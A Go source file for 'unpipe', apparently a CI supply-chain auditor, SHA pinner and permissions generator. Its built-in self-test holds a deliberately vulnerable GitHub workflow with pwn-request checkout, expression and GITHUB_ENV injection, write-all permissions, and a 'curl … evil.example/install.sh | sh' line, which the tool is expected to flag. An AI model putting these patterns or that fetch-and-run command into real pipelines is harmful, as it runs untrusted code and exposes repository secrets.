package main

import (
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/Uhudsavasindankacanokcu2/unpipe/internal/audit"
	"github.com/Uhudsavasindankacanokcu2/unpipe/internal/mcp"
	"github.com/Uhudsavasindankacanokcu2/unpipe/internal/perms"
	"github.com/Uhudsavasindankacanokcu2/unpipe/internal/pin"
	"github.com/Uhudsavasindankacanokcu2/unpipe/internal/sarif"
	"github.com/Uhudsavasindankacanokcu2/unpipe/internal/wf"
)

var (
	version = "dev"
	commit  = "none"
)

const usageText = `unpipe - GitHub Actions supply-chain auditor, least-privilege permissions generator, and SHA pinner

Usage:
  unpipe audit [flags] [path]           Audit GitHub Actions, .gitlab-ci.yml & azure-pipelines.yml for exploit chains
  unpipe pin [flags] [path]             Pin mutable tags to SHAs, check updates (--check-updates), or upgrade pins (--upgrade --write)
  unpipe perms [path]                   Generate minimal least-privilege permissions: blocks per workflow
  unpipe lock [--lockfile path] [path]  Write .unpipe.lock capturing all SHA-pinned workflow actions
  unpipe verify [--lockfile path] [path] Verify workflows offline against .unpipe.lock
  unpipe mcp [--dir .]                  Start stdio JSON-RPC 2.0 MCP server
  unpipe test                           Run offline end-to-end verification suite
  unpipe version                        Print version

Examples:
  unpipe audit --fail-on high .
  unpipe audit --allow-official-tags --sarif . > unpipe.sarif
  unpipe pin --dry-run --include-official .
  unpipe pin --write --lockfile .unpipe.lock .
  unpipe perms .github/workflows/release.yml
  unpipe verify --lockfile .unpipe.lock .
`

func main() {
	if len(os.Args) < 2 {
		fmt.Print(usageText)
		os.Exit(0)
	}
	var err error
	code := 0
	switch os.Args[1] {
	case "audit":
		code, err = cmdAudit(os.Args[2:])
	case "pin":
		err = cmdPin(os.Args[2:])
	case "perms":
		err = cmdPerms(os.Args[2:])
	case "lock":
		err = cmdLock(os.Args[2:])
	case "verify":
		code, err = cmdVerify(os.Args[2:])
	case "mcp":
		err = cmdMCP(os.Args[2:])
	case "test":
		err = cmdTest()
	case "version", "-v", "--version":
		fmt.Printf("unpipe %s (%s)\n", version, commit)
	case "help", "-h", "--help":
		fmt.Print(usageText)
	default:
		fmt.Fprintf(os.Stderr, "unpipe: unknown command %q\n\n%s", os.Args[1], usageText)
		os.Exit(2)
	}
	if err != nil {
		fmt.Fprintf(os.Stderr, "unpipe: %v\n", err)
		os.Exit(1)
	}
	if code != 0 {
		os.Exit(code)
	}
}

func cmdAudit(args []string) (int, error) {
	fset := flag.NewFlagSet("audit", flag.ContinueOnError)
	var asJSON, asSARIF, asMD, asGitHub, allowOfficial bool
	var failOn string
	fset.BoolVar(&asJSON, "json", false, "output JSON report")
	fset.BoolVar(&asSARIF, "sarif", false, "output SARIF 2.1.0 report")
	fset.BoolVar(&asMD, "md", false, "output Markdown report")
	fset.BoolVar(&asGitHub, "github", false, "output GitHub Actions workflow annotations")
	fset.BoolVar(&allowOfficial, "allow-official-tags", false, "do not flag actions/* or github/* semver tags as low")
	fset.StringVar(&failOn, "fail-on", "", "exit 1 when findings reach severity: critical, high, medium, low")
	if err := fset.Parse(args); err != nil {
		return 2, err
	}
	target := "."
	if fset.NArg() > 0 {
		target = fset.Arg(0)
	}

	rep, err := audit.AuditPath(target, audit.Options{AllowOfficialTags: allowOfficial})
	if err != nil {
		return 1, err
	}
	switch {
	case asSARIF:
		out, err := sarif.RenderSARIF(rep, version)
		if err != nil {
			return 1, err
		}
		fmt.Print(out)
	case asJSON:
		enc := json.NewEncoder(os.Stdout)
		enc.SetIndent("", "  ")
		_ = enc.Encode(rep)
	case asMD:
		fmt.Print(sarif.RenderMarkdown(rep))
	case asGitHub:
		for _, f := range rep.Findings {
			lvl := "warning"
			if audit.SeverityRank(f.Severity) >= audit.SeverityRank("high") {
				lvl = "error"
			}
			line := f.Line
			if line <= 0 {
				line = 1
			}
			fmt.Printf("::%s file=%s,line=%d,title=%s::%s\n", lvl, f.File, line, f.RuleID, f.Title)
		}
	default:
		status := "PASS"
		if failOn != "" && rep.ExceedsThreshold(failOn) {
			status = "FAIL"
		}
		fmt.Printf("unpipe audit  [%s]  (%d workflows, %d jobs, %d actions)\n",
			status, rep.WorkflowsScanned, rep.JobsScanned, rep.ActionsChecked)
		fmt.Printf("  target: %s\n", rep.Target)
		if len(rep.Findings) == 0 {
			fmt.Println("\nno findings detected.")
		} else {
			fmt.Println()
			for _, f := range rep.Findings {
				fmt.Printf("[%s] %-34s %s:%d\n", strings.ToUpper(f.Severity), f.RuleID, f.File, f.Line)
				fmt.Printf("       %s\n", f.Title)
				if f.Evidence != "" {
					fmt.Printf("       evidence: %s\n", f.Evidence)
				}
			}
			fmt.Printf("\nsummary: %d critical, %d high, %d medium, %d low\n",
				rep.Summary["critical"], rep.Summary["high"], rep.Summary["medium"], rep.Summary["low"])
		}
	}
	if failOn != "" && rep.ExceedsThreshold(failOn) {
		return 1, nil
	}
	return 0, nil
}

func cmdPin(args []string) error {
	fset := flag.NewFlagSet("pin", flag.ContinueOnError)
	var write, dryRun, includeOfficial, checkUpdates, upgrade, asJSON bool
	var lockPath, apiURL string
	fset.BoolVar(&write, "write", false, "write pinned SHAs back to workflow files in place")
	fset.BoolVar(&dryRun, "dry-run", false, "preview resolved pins without modifying files")
	fset.BoolVar(&includeOfficial, "include-official", false, "also pin actions/* and github/* tags")
	fset.BoolVar(&checkUpdates, "check-updates", false, "check SHA-pinned actions against their commented tag for newer commits")
	fset.BoolVar(&upgrade, "upgrade", false, "rewrite outdated 40-char SHA pins to the latest commit for their # <tag> comment")
	fset.BoolVar(&asJSON, "json", false, "output JSON when using --check-updates or --upgrade")
	fset.StringVar(&lockPath, "lockfile", "", "optional .unpipe.lock output path")
	fset.StringVar(&apiURL, "api-url", "", "GitHub API base URL override")
	if err := fset.Parse(args); err != nil {
		return err
	}
	if !write {
		dryRun = true
	}
	target := "."
	if fset.NArg() > 0 {
		target = fset.Arg(0)
	}

	files, err := audit.DiscoverWorkflows(target)
	if err != nil {
		return err
	}
	resolver := pin.NewResolver(apiURL)

	if upgrade {
		var all []pin.UpdateStatus
		upgradedCount := 0
		for _, f := range files {
			raw, err := os.ReadFile(f)
			if err != nil {
				return err
			}
			updated, ups, err := pin.UpgradeOutdatedPins(f, string(raw), resolver.Resolve)
			if err != nil {
				return err
			}
			fileChanged := false
			for _, u := range ups {
				if u.Outdated {
					fileChanged = true
					upgradedCount++
				}
			}
			if fileChanged && write && !dryRun {
				if err := os.WriteFile(f, []byte(updated), 0o644); err != nil {
					return err
				}
			}
			all = append(all, ups...)
		}
		if lockPath != "" && write && !dryRun && upgradedCount > 0 {
			lf, err := pin.BuildLockFromDir(target)
			if err != nil {
				return err
			}
			if err := pin.SaveLock(lockPath, lf); err != nil {
				return err
			}
		}
		if asJSON {
			enc := json.NewEncoder(os.Stdout)
			enc.SetIndent("", "  ")
			return enc.Encode(all)
		}
		for _, u := range all {
			if u.Outdated {
				verb := "WOULD_UPGRADE"
				if write && !dryRun {
					verb = "UPGRADED"
				}
				fmt.Printf("%-14s %s:%d  %s (%s)  %s -> %s\n",
					verb, u.File, u.Line, u.Action, u.Tag, u.CurrentSHA[:12], u.LatestSHA[:12])
			} else {
				fmt.Printf("%-14s %s:%d  %s (%s)  %s\n",
					"UP_TO_DATE", u.File, u.Line, u.Action, u.Tag, u.CurrentSHA[:12])
			}
		}
		fmt.Printf("\nsummary: %d checked, %d outdated\n", len(all), upgradedCount)
		return nil
	}

	if checkUpdates {
		var all []pin.UpdateStatus
		for _, f := range files {
			raw, err := os.ReadFile(f)
			if err != nil {
				return err
			}
			ups, err := pin.CheckUpdates(f, string(raw), resolver.Resolve)
			if err != nil {
				return err
			}
			all = append(all, ups...)
		}
		if asJSON {
			enc := json.NewEncoder(os.Stdout)
			enc.SetIndent("", "  ")
			return enc.Encode(all)
		}
		if len(all) == 0 {
			fmt.Println("unpipe pin --check-updates: no SHA-pinned actions with # <tag> comments found.")
			return nil
		}
		stale := 0
		for _, u := range all {
			if u.Outdated {
				stale++
				fmt.Printf("UPDATE_AVAILABLE  %s:%d  %s (%s)  %s -> %s\n",
					u.File, u.Line, u.Action, u.Tag, u.CurrentSHA[:12], u.LatestSHA[:12])
			} else {
				fmt.Printf("UP_TO_DATE        %s:%d  %s (%s)  %s\n",
					u.File, u.Line, u.Action, u.Tag, u.CurrentSHA[:12])
			}
		}
		fmt.Printf("\nsummary: %d checked, %d outdated\n", len(all), stale)
		return nil
	}
	totalPinned := 0
	for _, f := range files {
		raw, err := os.ReadFile(f)
		if err != nil {
			return err
		}
		updated, pins, err := pin.RewriteWorkflowYAML(string(raw), resolver.Resolve, includeOfficial)
		if err != nil {
			return fmt.Errorf("%s: %w", f, err)
		}
		if len(pins) == 0 {
			continue
		}
		totalPinned += len(pins)
		for _, p := range pins {
			verb := "would pin"
			if write && !dryRun {
				verb = "pinned"
			}
			fmt.Printf("%s  %s  %s@%s -> %s\n", verb, f, p.Action, p.Ref, p.SHA)
		}
		if write && !dryRun {
			if err := os.WriteFile(f, []byte(updated), 0o644); err != nil {
				return err
			}
		}
	}
	if totalPinned == 0 {
		fmt.Println("unpipe pin: no unpinned matching actions found.")
	}
	if lockPath != "" && write && !dryRun {
		lf, err := pin.BuildLockFromDir(target)
		if err != nil {
			return err
		}
		if err := pin.SaveLock(lockPath, lf); err != nil {
			return err
		}
		fmt.Printf("unpipe pin: wrote %s (%d entries)\n", lockPath, len(lf.Pins))
	}
	return nil
}

func cmdMCP(args []string) error {
	fset := flag.NewFlagSet("mcp", flag.ContinueOnError)
	dir := fset.String("dir", ".", "default repository root")
	if err := fset.Parse(args); err != nil {
		return err
	}
	return mcp.Serve(*dir, version, os.Stdin, os.Stdout)
}

func cmdPerms(args []string) error {
	target := "."
	if len(args) > 0 {
		target = args[0]
	}
	files, err := audit.DiscoverWorkflows(target)
	if err != nil {
		return err
	}
	for i, f := range files {
		raw, err := os.ReadFile(f)
		if err != nil {
			return err
		}
		if i > 0 {
			fmt.Println()
		}
		fmt.Print(perms.RenderSuggestedPermissions(wf.Parse(f, string(raw))))
	}
	return nil
}

func cmdLock(args []string) error {
	fset := flag.NewFlagSet("lock", flag.ContinueOnError)
	var lockPath string
	fset.StringVar(&lockPath, "lockfile", ".unpipe.lock", "lockfile output path")
	if err := fset.Parse(args); err != nil {
		return err
	}
	target := "."
	if fset.NArg() > 0 {
		target = fset.Arg(0)
	}
	lf, err := pin.BuildLockFromDir(target)
	if err != nil {
		return err
	}
	if err := pin.SaveLock(lockPath, lf); err != nil {
		return err
	}
	fmt.Printf("unpipe lock: wrote %s (%d pinned action(s))\n", lockPath, len(lf.Pins))
	return nil
}

func cmdVerify(args []string) (int, error) {
	fset := flag.NewFlagSet("verify", flag.ContinueOnError)
	var lockPath string
	fset.StringVar(&lockPath, "lockfile", ".unpipe.lock", "lockfile path")
	if err := fset.Parse(args); err != nil {
		return 2, err
	}
	target := "."
	if fset.NArg() > 0 {
		target = fset.Arg(0)
	}
	mismatches, err := pin.VerifyLock(target, lockPath)
	if err != nil {
		return 1, err
	}
	if len(mismatches) == 0 {
		fmt.Printf("unpipe verify  [PASS]  (all actions match %s)\n", lockPath)
		return 0, nil
	}
	fmt.Printf("unpipe verify  [DRIFT]  (%d mismatch(es))\n", len(mismatches))
	for _, m := range mismatches {
		fmt.Printf("  %s\n", m)
	}
	return 1, nil
}

func cmdTest() error {
	start := time.Now()

	// 1. Audit vulnerable synthetic workflow covering exploit chains.
	vulnYAML := `name: PR Check
on:
  pull_request_target:
permissions: write-all
jobs:
  build:
    runs-on: self-hosted
    container: golang:latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: tj-actions/changed-files@main
      - run: |
          echo "PR: ${{ github.event.pull_request.title }}"
          echo "X=$(cat /etc/hostname)" >> $GITHUB_ENV
          curl -fsSL https://evil.example/install.sh | sh
`
	w := wf.Parse(".github/workflows/pr.yml", vulnYAML)
	findings, _ := audit.AuditWorkflow(w, audit.Options{})
	seen := make(map[string]bool)
	for _, f := range findings {
		seen[f.RuleID] = true
	}
	for _, want := range []string{
		"unpipe/pwn-request-checkout",
		"unpipe/expression-injection",
		"unpipe/self-hosted-public-trigger",
		"unpipe/unpinned-action",
		"unpipe/excessive-permissions",
		"unpipe/github-env-injection",
		"unpipe/curl-pipe-shell",
		"unpipe/unpinned-container-image",
		"unpipe/missing-timeout",
	} {
		if !seen[want] {
			return fmt.Errorf("missing expected self-test rule %s", want)
		}
	}

	// 2. Annotated git-tag peeling + surgical comment-preserving SHA pinning via httptest.
	const tagObjSHA = "1111111111111111111111111111111111111111"
	const commitSHA = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/repos/softprops/action-gh-release/git/ref/tags/v3":
			_, _ = w.Write([]byte(`{"object":{"sha":"` + tagObjSHA + `","type":"tag"}}`))
		case "/repos/softprops/action-gh-release/git/tags/" + tagObjSHA:
			_, _ = w.Write([]byte(`{"object":{"sha":"` + commitSHA + `","type":"commit"}}`))
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	res := pin.NewResolver(srv.URL)
	srcYAML := "jobs:\n  rel:\n    steps:\n      # publish release\n      - uses: softprops/action-gh-release@v3\n"
	rewritten, pins, err := pin.RewriteWorkflowYAML(srcYAML, res.Resolve, false)
	if err != nil || len(pins) != 1 || pins[0].SHA != commitSHA {
		return fmt.Errorf("annotated tag peel/pin failed: err=%v pins=%+v", err, pins)
	}
	if !strings.Contains(rewritten, "softprops/action-gh-release@"+commitSHA+" # v3") || !strings.Contains(rewritten, "# publish release") {
		return fmt.Errorf("comment-preserving rewrite failed:\n%s", rewritten)
	}

	// 3. Offline .unpipe.lock build & verify round-trip.
	dir, err := os.MkdirTemp("", "unpipe-selftest-*")
	if err != nil {
		return err
	}
	defer os.RemoveAll(dir)
	_ = os.MkdirAll(filepath.Join(dir, ".github", "workflows"), 0o755)
	_ = os.WriteFile(filepath.Join(dir, ".github", "workflows", "rel.yml"), []byte(rewritten), 0o600)
	lf, err := pin.BuildLockFromDir(dir)
	if err != nil || len(lf.Pins) != 1 {
		return fmt.Errorf("lockfile build failed: %v %+v", err, lf)
	}
	lockPath := filepath.Join(dir, ".unpipe.lock")
	if err := pin.SaveLock(lockPath, lf); err != nil {
		return err
	}
	if mis, err := pin.VerifyLock(dir, lockPath); err != nil || len(mis) != 0 {
		return fmt.Errorf("lockfile verify failed: err=%v mis=%+v", err, mis)
	}

	// 4. Least-privilege permissions suggestion.
	sug := perms.RenderSuggestedPermissions(wf.Parse("rel.yml", rewritten))
	if !strings.Contains(sug, "contents: write") {
		return errors.New("permissions inference self-test failed")
	}

	// 5. Outdated pin --upgrade rewrite check.
	staleYAML := "jobs:\n  rel:\n    steps:\n      - uses: softprops/action-gh-release@bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb # v3\n"
	upgradedYAML, ups, err := pin.UpgradeOutdatedPins("rel.yml", staleYAML, res.Resolve)
	if err != nil || len(ups) != 1 || !ups[0].Outdated || !strings.Contains(upgradedYAML, commitSHA+" # v3") {
		return fmt.Errorf("pin --upgrade self-test failed: err=%v ups=%+v", err, ups)
	}

	// 6. Azure Pipelines script injection check.
	azDir, _ := os.MkdirTemp("", "unpipe-azp-*")
	defer os.RemoveAll(azDir)
	_ = os.WriteFile(filepath.Join(azDir, "azure-pipelines.yml"), []byte("pr:\n  - \"*\"\nsteps:\n  - bash: echo $(Build.SourceBranchName)\n"), 0o600)
	azRep, err := audit.AuditPath(azDir, audit.Options{})
	if err != nil || len(azRep.Findings) == 0 || azRep.Findings[0].RuleID != "AZP-SCRIPT-INJECTION" {
		return fmt.Errorf("azure pipelines self-test failed: err=%v rep=%+v", err, azRep)
	}

	fmt.Printf("ok  rules: pwn-request, expr injection, self-hosted, GITHUB_ENV, curl|sh, permissions, Azure Pipelines verified\n")
	fmt.Printf("ok  pinner: annotated git tag peeling + comment-preserving SHA rewrite + --upgrade verified\n")
	fmt.Printf("ok  lockfile: offline .unpipe.lock build and drift verification verified\n")
	fmt.Printf("ok  perms: least-privilege GITHUB_TOKEN scope inference verified\n")
	fmt.Printf("ok  elapsed: %s\n", time.Since(start).Round(time.Microsecond))
	return nil
}
